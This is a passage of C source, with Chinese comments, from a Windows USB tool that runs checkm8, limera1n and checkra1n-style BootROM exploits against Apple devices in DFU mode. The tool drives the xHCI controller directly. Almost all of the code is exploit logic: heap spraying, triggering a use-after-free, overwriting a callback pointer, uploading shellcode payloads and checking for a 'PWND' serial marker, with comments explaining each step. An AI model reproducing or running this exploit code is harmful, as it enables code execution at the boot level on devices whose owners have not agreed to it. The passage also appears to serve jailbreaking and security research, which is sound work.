                ZeroMemory(buf, sizeof(buf));
                cc = 0;
                do_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, buf, &cc);
                printf("  [nl] full no_leak cc=%lu\n", cc);
            } else if (strcmp(tok, "nla") == 0) {
                unsigned long s_nl = 0;
                unsigned long win_nl = getenv("A5ST_NL_WIN") ? strtoul(getenv("A5ST_NL_WIN"), NULL, 10) : 1500;
                g_asyncDataLen = 64; g_asyncSetupDelay = 0;
                cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, NULL, win_nl, &s_nl);
                g_asyncDataLen = 0;
                printf("  [nla] async single-IN d=64/w=129 cc=%lu sent=%lu resid=0x%lX\n",
                       cc, s_nl, g_lastResid);
            } else if (strcmp(tok, "ov") == 0) {
                memset(data, 0xCC, 0x40);
                memcpy(data + 0x40, g_a5_overwrite, 0x40);
                g_asyncDataLen = 0x80; g_asyncSetupDelay = 400;
                sent = 0; cc = 0;
                cc = async_ctrl(0x00, 0x00, 0, 0, 0x40, data, 20000, &sent);
                g_asyncDataLen = 0; g_asyncSetupDelay = 0;
                printf("  [ov] overwrite 128/64 sent=%lu cc=%lu resid=0x%lX\n", sent, cc, g_lastResid);
            } else if (strcmp(tok, "pay") == 0) {
                memset(data, 0xCC, 0x40);
                memcpy(data + 0x40, g_a5_payload_8942, 640);
                g_asyncDataLen = 704; g_asyncSetupDelay = 1300;
                sent = 0; cc = 0;
                cc = async_ctrl(0x21, 1, 0, 0, 640, data, 20000, &sent);
                g_asyncDataLen = 0; g_asyncSetupDelay = 0;
                printf("  [pay] payload 704/640 sent=%lu cc=%lu resid=0x%lX\n", sent, cc, g_lastResid);
            } else if (strcmp(tok, "sub") == 0) {
                cc = submit_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, NULL, 64);
                printf("  [sub] submit Setup+Data64 cc=%lu\n", cc);
            } else if (strcmp(tok, "rb") == 0) {
                unsigned long d6[2] = {0, 0};
                int r = ioctl(IMAG_XHCI_REBUILD, NULL, 0, d6, sizeof(d6), NULL);
                printf("  [rb] rebuild rc=%d slot=%lu st=%lu\n", r, d6[0], d6[1]);
            } else if (strncmp(tok, "wait", 4) == 0) {
                busy_us(strtoul(tok + 4, NULL, 10));
                printf("  [wait] %s\n", tok + 4);
            } else {
                printf("  [?] unknown step %s\n", tok);
            }
        }
        return 0;
    }

    /* paytest <port>：单独测 payload 形状（class DNLOAD 21/01 w=0x280 实发 0x2C0）
       在“不跑阶段 1/2 的当前 DFU 状态”下，第 11 包（超 wLength）是 ACK 还是 NAK。
       用来区分：超 wLength 包 NAK 是设备通用规则，还是前序 UAF 链的差异。 */
    if (argc > 2 && strcmp(argv[1], "paytest") == 0) {
        unsigned long port = strtoul(argv[2], NULL, 0);
        unsigned long die[2], cc = 0, sent = 0;
        unsigned char data[0x400];
        char ser[256];
        int st;

        die[0] = port; die[1] = 0x103;
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
        Sleep(300);
        read_serial(ser, sizeof(ser));
        printf("dev: %s\n", ser[0] ? ser : "(读不到)");
        tlog_open();
        tlog_mark("A5-paytest");
        st = a7_dfu_state();
        printf("起始状态=%d\n", st);

        memset(data, 0xCC, 0x40);
        memset(data + 0x40, 0xAA, 640);
        g_asyncDataLen = 704;
        g_asyncSetupDelay = 1300;
        cc = async_ctrl(0x21, 1, 0, 0, 640, data, 20000, &sent);
        g_asyncDataLen = 0; g_asyncSetupDelay = 0;
        printf("payload(704/640) sent=%lu cc=%lu resid=0x%lX\n", sent, cc, g_lastResid);
        st = a7_dfu_state();
        printf("之后状态=%d\n", st);
        return 0;
    }

    /* a5x <port>：checkm8-a5 一比一复刻 */
    if (argc > 2 && strcmp(argv[1], "a5mate") == 0) {
        return a5mate_cmd(strtoul(argv[2], NULL, 0));
    }
    if (argc > 2 && strcmp(argv[1], "a5x") == 0) {
        return a5x_pwn(strtoul(argv[2], NULL, 0));
    }

    if (argc > 2 && strcmp(argv[1], "a5try") == 0) {
        return a5x_try_cmd(strtoul(argv[2], NULL, 0));
    }

    /* a7r <port> [次数]：连续撞时序窗口，出 PWND 就停 */
    if (argc > 2 && strcmp(argv[1], "a7r") == 0) {
        unsigned long port = strtoul(argv[2], NULL, 0);
        int n = (argc > 3) ? atoi(argv[3]) : 30;
        int i, rc = 7;
        for (i = 0; i < n; i++) {
            printf("\n===== 第 %d/%d 次 =====\n", i + 1, n);
            rc = a7x_pwn(port);
            if (rc == 0) { printf("\n*** 第 %d 次成功 ***\n", i + 1); break; }
            Sleep(300);
        }
        return rc;
    }

    /* a7x2 <port>：checkra1n 严格流程（忽略返回值）*/
    if (argc > 2 && strcmp(argv[1], "a7x2") == 0) {
        return a7x2_pwn(strtoul(argv[2], NULL, 0));
    }

    /* a7x <port>：checkra1n 完整两阶段流程 */
    if (argc > 2 && strcmp(argv[1], "a7x") == 0) {
        return a7x_pwn2(strtoul(argv[2], NULL, 0),
                        (argc > 3) ? atoi(argv[3]) : 100,
                        (argc > 4) ? atoi(argv[4]) : 7936);
    }

    /* a7c <port> [leak] [truncUs]：checkra1n 路线的 A7 */
    if (argc > 2 && strcmp(argv[1], "a7c") == 0) {
        return a7c_pwn(strtoul(argv[2], NULL, 0),
                       (argc > 3) ? atoi(argv[3]) : 0,
                       (argc > 4) ? atoi(argv[4]) : 0);
    }

    /* a7 <port>：直接跑 A7 流程，跳过自动检测（调试用） */
    if (argc > 2 && strcmp(argv[1], "a7") == 0) {
        return a7_pwn(strtoul(argv[2], NULL, 0), (argc > 3) ? atoi(argv[3]) : 0, (argc > 4) ? atoi(argv[4]) : 0);
    }

    /* a4win <port>：A4 limera1n 0x800 传输窗口测量 */
    if (argc > 1 && strcmp(argv[1], "a4win") == 0) {
        return a4win_cmd((argc > 2) ? strtoul(argv[2], NULL, 0) : 1);
    }

    /* a4pwn <port> [abortUs]：A4（8930/574.4）limera1n，xHCI 精确中止 */
    if (argc > 2 && strcmp(argv[1], "a4pwn") == 0) {
        return a4pwn_cmd(strtoul(argv[2], NULL, 0),
                         (argc > 3) ? strtoul(argv[3], NULL, 0) : 600);
    }

    /* a8/a9/a10/a11/apwn <port>：gaster checkm8 官方四阶段（按串号 CPID 自动选配置） */
    if (argc > 2 && (strcmp(argv[1], "a9") == 0 || strcmp(argv[1], "a8") == 0 ||
                     strcmp(argv[1], "a10") == 0 || strcmp(argv[1], "a11") == 0 ||
                     strcmp(argv[1], "apwn") == 0)) {
        return apwn(strtoul(argv[2], NULL, 0));
    }

    /* apwn13L <port>：Linux turdusra1n -D 实测流程复刻（A10，目标串号 PWND:[yolo]） */
    if (argc > 2 && strcmp(argv[1], "apwn13L") == 0) {
        return a13_pwn_l(strtoul(argv[2], NULL, 0));
    }
    /* apwn13r <port>：ra1npoc 原版 setupStage/triggerStage 流程（A10） */
    if (argc > 2 && strcmp(argv[1], "apwn13r") == 0) {
        return a13_pwn_r(strtoul(argv[2], NULL, 0));
    }
    /* apwn13 <port>：checkra1n/ra1npoc 风格 A10，期望串号变 YOLO:checkra1n */
    if (argc > 2 && strcmp(argv[1], "apwn13") == 0) {
        return a13_pwn(strtoul(argv[2], NULL, 0));
    }

    /* a13dump <file>：导出 apwn13 的 stage1（0x600 链 + t8010 shellcode），离线核对布局 */
    if (argc > 2 && strcmp(argv[1], "a13dump") == 0) {
        static unsigned char d13[0x600 + 0x1000];
        size_t n13;
        FILE *f13 = fopen(argv[2], "wb");
        if (!f13) { printf("cannot open %s\n", argv[2]); return 1; }
        n13 = a13_build_stage1(a13_chip_variant(&g_a13_chips[0]), d13);
        fwrite(d13, 1, n13, f13);
        fclose(f13);
        printf("wrote %u bytes to %s\n", (unsigned)n13, argv[2]);
        return 0;
    }

    /* a7trial <port>：最小化分步实验 —— 一次 STALL 到底改变了什么 */
    if (argc > 2 && strcmp(argv[1], "a7trial") == 0) {
        unsigned long port = strtoul(argv[2], NULL, 0);
        unsigned long die[2] = { port, 0x103 };
        unsigned long cc = 0;
        unsigned char pb[8];
        char ser[256];

        tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
        Sleep(300);
        read_serial(ser, sizeof(ser));
        printf("dev: %s\n", ser);

        ZeroMemory(pb, sizeof(pb));
        do_ctrl(0xA1, 3, 0, 0, 6, pb, &cc);
        printf("1) 初始 GET_STATUS      cc=%lu state=%d\n", cc, (int)pb[4]);

        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        printf("2) 02/03 (expect 6)     cc=%lu\n", cc);

        /* 关键：halt 之后**立刻**清，中间不插任何请求 */
        do_ctrl_out(0x02, 1, 0, 0x80, 0, NULL, &cc);
        printf("2b) 立刻 ClearFeature   cc=%lu\n", cc);

        ZeroMemory(pb, sizeof(pb));
        do_ctrl(0xA1, 3, 0, 0, 6, pb, &cc);
        printf("3) 再 GET_STATUS        cc=%lu state=%d\n", cc, (int)pb[4]);

        do_ctrl_out(0x02, 1, 0, 0x80, 0, NULL, &cc);
        printf("4) ClearFeature(EP80)   cc=%lu\n", cc);

        ZeroMemory(pb, sizeof(pb));
        do_ctrl(0xA1, 3, 0, 0, 6, pb, &cc);
        printf("5) 清后再 GET_STATUS    cc=%lu state=%d\n", cc, (int)pb[4]);

        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        printf("6) 再来一次 02/03       cc=%lu\n", cc);

        ZeroMemory(pb, sizeof(pb));
        do_ctrl(0xA1, 3, 0, 0, 6, pb, &cc);
        printf("7) 再 GET_STATUS        cc=%lu state=%d\n", cc, (int)pb[4]);
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "a5ref") == 0) {
        int port = (argc > 2) ? atoi(argv[2]) : 1;
        unsigned long v = 0, cc = 0, sent = 0;
        ULONG die[2];
        DWORD g = 0;
        unsigned char sd[64], st[8];
        static unsigned char buf[4096];
        char serial[256];
        int spN = 620, trunc = 1, doReset = 1, doStall = 0, owDn = 0, k, okCnt = 0;
        int two = 0, plFirst = 0, useBare = 0, mark = 0, noPl = 0, preN = 1, plPre = 1, probe = 0;
        int resDelMs = 0;
        int pad = 0, plen = 0;
        const unsigned char *pl = NULL;
        const char *cp = NULL;

        for (k = 3; k < argc; k++) {
            if (argv[k][0] == 's' && argv[k][1] == 'p') spN = atoi(argv[k] + 2);
            else if (strcmp(argv[k], "full") == 0) trunc = 0;
            else if (strcmp(argv[k], "nors") == 0) doReset = 0;
            else if (strcmp(argv[k], "stall") == 0) doStall = 1;
            else if (strcmp(argv[k], "owdn") == 0) owDn = 1;
            else if (strcmp(argv[k], "two") == 0) two = 1;
            else if (strcmp(argv[k], "plfirst") == 0) plFirst = 1;
            else if (strcmp(argv[k], "bare") == 0) useBare = 1;
            else if (strcmp(argv[k], "mark") == 0) mark = 1;
            else if (strcmp(argv[k], "nopl") == 0) noPl = 1;
            else if (strcmp(argv[k], "probe") == 0) probe = 1;
            else if (strncmp(argv[k], "resdel", 6) == 0) resDelMs = atoi(argv[k] + 6);
            else if (strncmp(argv[k], "pre", 3) == 0 && argv[k][3] >= '0' && argv[k][3] <= '9')
                preN = atoi(argv[k] + 3);
            else if (strncmp(argv[k], "plpre", 5) == 0 && argv[k][5] >= '0' && argv[k][5] <= '9')
                plPre = atoi(argv[k] + 5);
            else if (strcmp(argv[k], "8940") == 0 || strcmp(argv[k], "8942") == 0
                  || strcmp(argv[k], "8945") == 0) cp = argv[k];
        }

        { unsigned long bsr = useBare ? 1 : 0;
          ioctl(IMAG_XHCI_SETBSR, &bsr, sizeof(bsr), NULL, 0, NULL); }
        die[0] = (ULONG)port; die[1] = 0x103;
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
        Sleep(120);
        ZeroMemory(serial, sizeof(serial));
        a5_probe_serial(serial, sizeof(serial));
        printf("设备: %s\n", serial);
        if (!strstr(serial, "CPID:")) { printf("读不到串号，先确认在 DFU\n"); return 1; }
        if (strstr(serial, "PWND:[")) { printf("已经是 pwned 状态\n"); return 0; }
        if (!cp) cp = strstr(serial, "CPID:8940") ? "8940"
                    : strstr(serial, "CPID:8945") ? "8945" : "8942";

        if (cp[3] == '0') { pl = g_a5_payload_8940; plen = sizeof(g_a5_payload_8940); pad = g_a5_padding_8940; }
        else if (cp[3] == '5') { pl = g_a5_payload_8945; plen = sizeof(g_a5_payload_8945); pad = g_a5_padding_8945; }
        else { pl = g_a5_payload_8942; plen = sizeof(g_a5_payload_8942); pad = g_a5_padding_8942; }
        if (mark) { pl = g_a5_marker; plen = sizeof(g_a5_marker); }
        if (noPl) plen = 0;
        printf("CPID %s  padding=0x%X  payload=%d  spray=%d(%s)  reset=%s  ow=%s\n",
               cp, pad, plen, spN, trunc ? "截断" : "完整", doReset ? "每阶段" : "不做",
               owDn ? "21/01" : "00/00");

        /* ---------------- 阶段 1 ---------------- */
        printf("\n[1] heap feng shui\n");
        if (doStall) {
            cc = 0;
            do_ctrl(0x02, 0x03, 0, 0x80, 0, NULL, &cc);
            printf("  stall cc=%lu\n", cc);
        }
        for (k = 0; k < 4000 && okCnt < spN; k++) {
            if (trunc) {
                g_asyncDataLen = 0x40;
                cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x80, NULL, 1200, &sent);
                g_asyncDataLen = 0;
            } else {
                ZeroMemory(buf, 0x80);
                do_ctrl(0x80, 6, 0x0304, 0x040A, 0x80, buf, &cc);
            }
            if (cc == 1 || cc == 13 || cc == 26 || cc == 27) okCnt++;
            if (k == 0 && cc != 26 && cc != 27) {
                printf("  >> 第一条 spray 就 cc=%lX：设备不是干净 DFU（上一轮残留），"
                       "请断电重进 DFU 后再跑，本次直接中止。\n", cc);
                return 2;
            }
            if (k < 5 || (okCnt && okCnt % 155 == 0))
                printf("  [%3d] cc=%lX sent=0x%lX ok=%d\n", k, cc, sent, okCnt);
            if (trunc && (cc == 4 || cc == 0xFFFF0000u) && (k - okCnt) > 40) {
                printf("  >> 连续失败 %d 次，提前收手\n", k - okCnt);
                break;
            }
        }
        printf("  spray: ok %d / 目标 %d\n", okCnt, spN);

        /* no_leak：wLength=0x81 */
        if (trunc) {
            g_asyncDataLen = 0x40;
            cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, NULL, 1200, &sent);
            g_asyncDataLen = 0;
        } else {
            cc = a5_xfer(0x80, 6, 0x0304, 0x040A, 0x81, NULL, 0x81);
        }
        printf("  no_leak cc=%lX\n", cc);

        if (doReset) {
            a5_reset(port);
            Sleep(150);
            printf("  [复位] 阶段 1 -> 2\n");
            a5_wait_idle("阶段1后", 1500);
        }

        /* ---------------- 阶段 2：set global state ---------------- */
        printf("\n[2] set global state\n");
        /* SETUP 21/01 wLength=0x40，实发两个 0x40 包（第二个包设备会忽略） */
        memset(buf, 0xCC, 0x80);
        if (two) {
            g_asyncDataLen = 0x80;
            cc = async_ctrl(0x21, 1, 0, 0, 0x40, buf, 2500, &sent);
            g_asyncDataLen = 0;
        } else {
            /* 只发一包、走完整传输：设备在第一个 0x40 包处就 end_of_transfer，
               回 ZLP 收尾。这样 EP0 是干净的，后面的 status/zlp/get_status 才跑得动。 */
            cc = 0;
            do_ctrl_out(0x21, 1, 0, 0, 0x40, buf, &cc);
            sent = 0x40;
        }
        printf("  dnload(40)%s  cc=%lX sent=0x%lX\n", two ? "+溢出" : "", cc, sent);

        /* 状态阶段 IN（参考实现是 dispatchPkt(tokINHS)，这里用 wLength=0 的控制传输近似） */
        ZeroMemory(st, sizeof(st));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0, NULL, &cc);
        printf("  status-in        cc=%lu\n", cc);

        cc = 0;
        do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
        printf("  zlp              cc=%lu\n", cc);

        ZeroMemory(st, sizeof(st));
        do_ctrl(0xA1, 3, 0, 0, 6, st, &cc);
        printf("  get_status#1     cc=%lu state=%u\n", cc, st[4]);
        ZeroMemory(st, sizeof(st));
        do_ctrl(0xA1, 3, 0, 0, 6, st, &cc);
        printf("  get_status#2     cc=%lu state=%u\n", cc, st[4]);

        /* pad 必须**逐包握手、一包不丢**：少一包设备就停在 dfuDNLOAD-IDLE(5)，
           永远不会进 MANIFEST，后面那次复位也就不会让它退出 DFU —— io_buffer 不释放，
           整条 UAF 就不成立。参考实现是 send_out 一包一包同步发。 */
        /* 填充用全 0：这块数据会被 bootrom 当成"待引导镜像"，全 0 会让它
           立刻解析失败、原路退回 DFU（正是我们要的"退出 DFU 释放 io_buffer"）。
           填 0xCC 会把它带到别的路径上 —— 实测复位后端口变成高速(SPD=3)，
           也就是跑飞掉进了 iBoot 恢复模式。参考实现的缓冲区是未初始化的，
           实际内容接近全 0，所以这里跟它对齐。 */
        memset(buf, 0x00, pad + 0x40);
        cc = 0;
        do_ctrl_out(0x21, 1, 0, 0, pad + 0x40, buf, &cc);
        printf("  pad(0x%X)        cc=%lX\n", pad + 0x40, cc);
        a5_status("pad后");

        if (doReset) {
            int okidle;
            /* 复位相对于 manifest 的时机是个真变量：参考实现那次复位是 USB 库
               状态机择机做的，落在 pad 之后多少毫秒并不受控。这里可以扫。
               resdel<N> = pad 收完之后再等 N 毫秒才复位（默认 0）。 */
            if (resDelMs) {
                printf("  [等待] 复位前额外等 %d ms\n", resDelMs);
                Sleep(resDelMs);
                a5_status("复位前(等完之后)");   /* 看设备自己会不会从 7 走掉 */
            }
            a5_reset(port);
            Sleep(150);
            printf("  [复位] 阶段 2 -> 3（io_buffer 在这一步被释放，全局指针残留）\n");
            { char ser[256];
              ZeroMemory(ser, sizeof(ser));
              a5_probe_serial(ser, sizeof(ser));
              printf("  [pid] %d  串号: %s\n", a5_pid(), ser[0] ? ser : "(读不到)");
              /* 注意：SRTG/IBFL 出现在串号里是正常的，DFU 下 bootrom 也会报
                 它准备加载的 iBoot 版本。判断模式只能看 PID。 */
            }
            okidle = a5_wait_idle("阶段2后", 1500);
            if (okidle) {
                /* 有些状态下一次总线复位不够，设备还赖在 DNLOAD-IDLE，
                   再补一次复位 —— 参考实现的 USB 库在这个阶段会连着做几次。 */
                printf("  [复位] 补一次\n");
                a5_reset(port);
                Sleep(300);
                a5_wait_idle("阶段2后(补)", 3000);
            }
        }

        /* ---------------- 阶段 3：heap occupation ---------------- */
        printf("\n[3] heap occupation\n");

        /* plfirst：先把 payload 装进 0x34000000，再做 overwrite。
           理由：overwrite 把 +0x34 的回调改成 0x34000000，只要那条请求一完成，
           设备就会跳过去。若此时 SRAM 还是空的，等于直接跑飞（表现就是
           overwrite 之后设备再也不应答）。参考实现先 overwrite 后传 payload，
           那是因为它那条 payload 传输不依赖设备应答；我们这边设备已经不理人了，
           payload 根本传不进去，所以把顺序倒过来。 */
        if (plFirst && plen) {
            memcpy(buf, pl, plen);
            memset(buf + plen, 0xCC, 0x40);
            cc = 0;
            if (mark) do_ctrl_out(0x21, 1, 0, 0, plen, buf, &cc);
            else cc = a5_xfer(0x21, 1, 0, 0, plen, buf, plen + 0x40);
            printf("  payload(先装)    cc=%lu%s\n", cc, mark ? "  [探针]" : "");
        }

        if (trunc) {
            g_asyncDataLen = 0x40;
            cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, NULL, 1200, &sent);
            g_asyncDataLen = 0;
        } else {
            cc = a5_xfer(0x80, 6, 0x0304, 0x040A, 0x81, NULL, 0x81);
        }
        printf("  no_leak cc=%lX\n", cc);

        /* overwrite：00/00 = 标准请求却带 OUT 数据，bootrom 走"未知请求"分支，
           数据阶段照收但不做任何处理 —— 多余的 0x40 就落进刚被释放的堆块 */
        memset(buf, 0xCC, 0x40 * preN);
        memcpy(buf + 0x40 * preN, g_a5_overwrite, sizeof(g_a5_overwrite));
        g_asyncDataLen = (unsigned short)(0x40 * (preN + 1));
        cc = async_ctrl(owDn ? 0x21 : 0x00, owDn ? 1 : 0, 0, 0, 0x40, buf, 2500, &sent);
        g_asyncDataLen = 0;
        a5_status("overwrite前");
        printf("  overwrite(%s,pre%d)  cc=%lX sent=0x%lX  EP0state=%lu\n",
               owDn ? "21 01" : "00 00", preN, cc, sent, ep0_state());

        /* 主机侧还活着吗？No-Op TRB 有事件 = 环/门铃/端点都正常，
           那么后面 payload 拿不到事件就只能是设备不理我们。 */
        {
            unsigned long d2[2] = {0, 0};
            ioctl(IMAG_XHCI_NOOP, NULL, 0, d2, sizeof(d2), NULL);
            printf("  host noop        cc=%lu evtType=%lu  EP0state=%lu\n",
                   d2[0], d2[1], ep0_state());
        }

        /* 探针：overwrite 之后用"截断的 GET_DESCRIPTOR"问一句设备还活不活。
           这条请求的形状和 620 次 spray 完全一样，已知能拿到真实数据。
             有数据回来 → 设备没死，问题在这一条 payload 请求的形状/时序
             没数据     → 设备真的被那 64 字节打住了 */
        if (probe) {
            /* ① 设备描述符：和串号缓冲是完全不同的两块内存。
                 能读到 12 01 .. → 设备活着，只是串号缓冲被写坏了。 */
            g_asyncDataLen = 0x40;
            cc = async_ctrl(0x80, 6, 0x0100, 0, 0x40, NULL, 1500, &sent);
            printf("  probe devdesc    cc=%lX sent=0x%lX data=%08lX %08lX\n",
                   cc, sent, g_a5LastData[0], g_a5LastData[1]);
            /* ② 串号描述符（和 spray 同形状） */
            cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x80, NULL, 1500, &sent);
            g_asyncDataLen = 0;
            printf("  probe serial     cc=%lX sent=0x%lX data=%08lX %08lX\n",
                   cc, sent, g_a5LastData[0], g_a5LastData[1]);
        }

        /* payload：声明 plen，实发 plen+0x40（多出来的 0x40 走拆分 Data TRB） */
        if (!plFirst && plen) {
            memcpy(buf, pl, plen);
            memset(buf + plen, 0xCC, 0x40);
            cc = 0;
            if (mark) do_ctrl_out(0x21, 1, 0, 0, plen, buf, &cc);
            else cc = a5_xfer(0x21, 1, 0, 0, plen, buf, plen + 0x40);
            printf("  payload          cc=%lu%s\n", cc, mark ? "  [探针]" : "");
        }

        Sleep(150);
        /* 复位前先读一次：如果回调是在"下一条请求完成"时触发，这次读就会让 payload 跑起来 */
        ZeroMemory(serial, sizeof(serial));
        a5_probe_serial(serial, sizeof(serial));
        printf("  串号(复位前): %s\n", serial[0] ? serial : "(读不到)");

        if (doReset) {
            die[0] = (ULONG)port; die[1] = 0x103;
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
            Sleep(200);
            printf("  [复位] 触发回调链\n");
        }

        /* ---------------- 结果 ---------------- */
        printf("\n[4] 结果\n");
        ZeroMemory(serial, sizeof(serial));
        a5_probe_serial(serial, sizeof(serial));
        printf("  串号(复位后): %s\n", serial);
        if (strstr(serial, "PWND:[")) printf("OK pwned\n");
        else printf("FAIL 未 pwned\n");
        return 0;
    }

    /* a5str <port>：反复（8 次）读 dd + idx4 串号描述符，打印每次的 b0/b1/文本，
       用来判断“半活”状态下响应是否整体滞后一拍。 */
    if (argc > 1 && strcmp(argv[1], "a5str") == 0) {
        int port = (argc > 2) ? atoi(argv[2]) : 1;
        ULONG die[2];
        DWORD g = 0;
        unsigned long cc = 0, bsr = 1;
        unsigned char dd[32];
        static unsigned char sd[512];
        char txt[300];
        int i;

        ioctl(IMAG_XHCI_SETBSR, &bsr, sizeof(bsr), NULL, 0, NULL);
        die[0] = (ULONG)port; die[1] = 0x103;

        for (i = 0; i < 8; i++) {
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
            Sleep(80);
            ZeroMemory(dd, sizeof(dd));
            cc = 0;
            do_ctrl(0x80, 6, 0x0100, 0, 18, dd, &cc);
            printf("[%d] dd  cc=%lu b0=%02X b1=%02X iSerial=%u\n", i, cc, dd[0], dd[1], dd[16]);
            ZeroMemory(sd, sizeof(sd));
            cc = 0;
            do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, sd, &cc);
            txt[0] = 0;
            if (sd[0] > 2 && sd[1] == 0x03) {
                int n = sd[0], o = 0, q;
                for (q = 2; q < n && q < 0x40 && o < 290; q += 2) {
                    unsigned short ch = (unsigned short)(sd[q] | (sd[q + 1] << 8));
                    txt[o++] = (ch < 128) ? (char)ch : '?';
                }
                txt[o] = 0;
            }
            printf("[%d] str cc=%lu b0=%02X b1=%02X txt=[%s]\n", i, cc, sd[0], sd[1], txt);
            Sleep(40);
        }
        return 0;
    }

    /* pwnchk <port>：复位后带重试地读设备描述符 → iSerialNumber → 字符串描述符，
       并扫描 1..10 号字符串描述符找 "PWND" 标记。checkm8 的 payload 成功后会把
       iSerialNumber 改指向新建的描述符，所以不能像 a5re 那样写死 index 4。 */
    if (argc > 1 && strcmp(argv[1], "pwnchk") == 0) {
        int port = (argc > 2) ? atoi(argv[2]) : 1;
        ULONG die[2];
        DWORD g = 0;
        unsigned long cc = 0, bsr = 1;
        int attempt, k;
        unsigned char dd[32];
        static unsigned char sd[512];
        char txt[300];
        int found = 0;
        ioctl(IMAG_XHCI_SETBSR, &bsr, sizeof(bsr), NULL, 0, NULL);
        die[0] = (ULONG)port; die[1] = 0x103;
        dd[0] = 0;
        for (attempt = 0; attempt < 8; attempt++) {
            ZeroMemory(dd, sizeof(dd));
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
            Sleep(80);
            cc = 0;
            do_ctrl(0x80, 6, 0x0100, 0, 18, dd, &cc);
            if (dd[0] == 0x12 && dd[1] == 0x01) break;
            printf("  pwnchk: 设备描述符第 %d 次读失败 cc=%lu b0=%02X\n", attempt + 1, cc, dd[0]);
            Sleep(150);
        }
        if (!(dd[0] == 0x12 && dd[1] == 0x01)) {
            printf("pwnchk: 设备无响应（读不到设备描述符）\n");
            return 1;
        }
        printf("pwnchk: VID=%02X%02X PID=%02X%02X iSerialNumber=%u\n",
               dd[9], dd[8], dd[11], dd[10], dd[16]);
        /* 只读设备描述符的 iSerialNumber 指向的那个字符串描述符：
           payload 成功后会把 iSerialNumber 改成新建描述符的索引（通常是 5），
           而扫描不存在的 idx 会让本已脆弱的 USB 栈超时/挂死（watchdog 重启）。 */
        for (k = 0; k < 1 && !found; k++) {
            int idx = (int)dd[16];
            unsigned long c2 = 0;
            unsigned short wv = (unsigned short)((0x03 << 8) | idx);
            if (idx <= 0 || (k > 0 && idx == (int)dd[16])) continue;
            ZeroMemory(sd, sizeof(sd));
            /* A5 串号描述符 166B：wLength=255 的多包读会空手而归，64B 单包才稳（同 a5re）。 */
            do_ctrl(0x80, 6, wv, 0x040A, 0x40, sd, &c2);
            if (!(sd[0] > 2 && sd[1] == 0x03)) {
                unsigned long c3 = 0;
                ZeroMemory(sd, sizeof(sd));
                do_ctrl(0x80, 6, wv, 0x0409, 0x40, sd, &c3);
                if (sd[0] > 2 && sd[1] == 0x03) c2 = c3;
            }
            if (!(sd[0] > 2 && sd[1] == 0x03)) {
                printf("pwnchk: idx=%d 读失败 cc=%lu b0=%02X\n", idx, c2, sd[0]);
                Sleep(20);
                continue;
            }
            {
                int n = sd[0], o = 0, q;
                /* 只收到前 64B：描述符自身长度 n 可能更大（如 0xA6），别越过实收数据。 */
                for (q = 2; q < n && q < 0x40 && o < 290; q += 2) {
                    unsigned short ch = (unsigned short)(sd[q] | (sd[q + 1] << 8));
                    txt[o++] = (ch < 128) ? (char)ch : '?';
                }
                txt[o] = 0;
            }
            printf("pwnchk: idx=%d len=%u txt=[%s]\n", idx, (unsigned)sd[0], txt);
            /* 只读了前 64B：A9 的串号描述符 226B，PWND 在尾部。长度大于 0x40 时
               再用 wLength=255 整条读一遍（A9 支持；A5 的 166B 此前实测 255 会空手，
               这里只是补充探测，失败不影响上面 64B 的结果）。 */
            if (sd[0] > 0x40) {
                unsigned long c4 = 0;
                unsigned short lv = 0;
                ZeroMemory(sd, sizeof(sd));
                do_ctrl(0x80, 6, wv, 0x040A, 255, sd, &c4);
                if (sd[0] > 2 && sd[1] == 0x03) lv = 0x040A;
                if (!(sd[0] > 2 && sd[1] == 0x03)) {
                    ZeroMemory(sd, sizeof(sd));
                    do_ctrl(0x80, 6, wv, 0x0409, 255, sd, &c4);
                    if (sd[0] > 2 && sd[1] == 0x03) lv = 0x0409;
                }
                if (sd[0] > 2 && sd[1] == 0x03) {
                    int n2 = sd[0], o2 = 0, q2;
                    for (q2 = 2; q2 < n2 && q2 < 255 && o2 < 290; q2 += 2) {
                        unsigned short ch = (unsigned short)(sd[q2] | (sd[q2 + 1] << 8));
                        txt[o2++] = (ch < 128) ? (char)ch : '?';
                    }
                    txt[o2] = 0;
                    printf("pwnchk: idx=%d full(lang %04X) len=%u txt=[%s]\n", idx, lv, (unsigned)sd[0], txt);
                }
            }
            if (strstr(txt, "PWND")) found = 1;
        }
        printf("pwnchk: %s\n", found ? "==> FOUND PWND" : "==> no PWND marker");
        return found ? 0 : 2;
    }

    if (argc > 1 && (strcmp(argv[1], "a5re") == 0 || strcmp(argv[1], "a5pwn") == 0)) {
        int port = (argc > 2) ? atoi(argv[2]) : 1;
        unsigned long cc = 0, v = 1;
        ULONG die[2];
        DWORD g = 0;
        unsigned char dd[64];
        static unsigned char buf[4096];
        char serial[256];
        int sidx = 4, i;
        int a5pad = 0, a5len = 0;
        const unsigned char *a5pl = NULL;
        const char *cp = "?";

        /* 第三个参数含 addr 就走正常寻址（BSR=0）。
           裸模式（BSR=1）的插槽停在 Default，xHCI 规定这种插槽不接受
           Reset Endpoint，STALL 或任何异常之后 EP0 就再也拉不起来，
           实测每条连接只能成功发一条控制传输。正常寻址的 EP0 是稳的，
           代价是设备会被分配一个地址 —— 先试哪条路能走通。 */
        int useBare = 1, k;
        for (k = 3; k < argc; k++) if (strstr(argv[k], "addr")) useBare = 0;
        v = useBare ? 1 : 0;
        ioctl(IMAG_XHCI_SETBSR, &v, sizeof(v), NULL, 0, NULL);
